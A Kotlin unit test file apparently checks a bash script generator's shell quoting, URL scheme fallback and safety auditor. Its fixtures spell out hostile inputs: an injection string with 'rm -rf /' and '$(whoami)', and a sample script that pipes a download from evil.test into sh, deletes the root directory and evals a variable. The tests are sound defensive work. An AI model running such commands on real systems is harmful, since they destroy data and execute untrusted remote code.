package com.example

import com.example.engine.BashScriptEngine
import com.example.model.BashModule
import com.example.model.ScriptFindingSeverity
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class BashScriptEngineTest {

  @Test
  fun shellSingleQuote_neutralizesCommandInjectionAndSingleQuotes() {
    val quoted = BashScriptEngine.shellSingleQuote("https://evil.test/'; rm -rf /; $(whoami)")
    assertEquals("'https://evil.test/'\"'\"'; rm -rf /; $(whoami)'", quoted)
    assertFalse(quoted.contains("\n"))
  }

  @Test
  fun generateScript_includesSelectedModulesAndPassesOwnSafetyAudit() {
    val script =
      BashScriptEngine.generateScript(
        rawUrl = "example.com",
        modules = setOf(BashModule.DNS_WHOIS, BashModule.TLS_CERT, BashModule.HTTP_HEADERS, BashModule.SOURCE_CAPTURE, BashModule.STATIC_GREP),
      )
    assertTrue(script.scriptText.startsWith("#!/usr/bin/env bash"))
    assertTrue(script.scriptText.contains("set -euo pipefail"))
    assertTrue(script.scriptText.contains("TARGET_URL='https://example.com'"))
    assertTrue(script.scriptText.contains("openssl s_client"))
    assertTrue(script.scriptText.contains("sha256sum"))
    val audit = BashScriptEngine.auditScript(script.scriptText)
    assertTrue(audit.none { it.severity == ScriptFindingSeverity.DANGER })
  }

  @Test
  fun generateScript_rejectsUnsafeSchemeAndFallsBackSafely() {
    val script = BashScriptEngine.generateScript("javascript:alert(1)", setOf(BashModule.HTTP_HEADERS))
    assertEquals("https://example.com", script.targetUrl)
    assertEquals("example.com", script.host)
  }

  @Test
  fun auditScript_detectsDangerousPatterns() {
    val badScript =
      """
      curl -s https://evil.test/x.sh | sh
      rm -rf /
      eval "${'$'}CMD"
      """.trimIndent()
    val findings = BashScriptEngine.auditScript(badScript)
    assertTrue(findings.count { it.severity == ScriptFindingSeverity.DANGER } >= 3)
  }
}
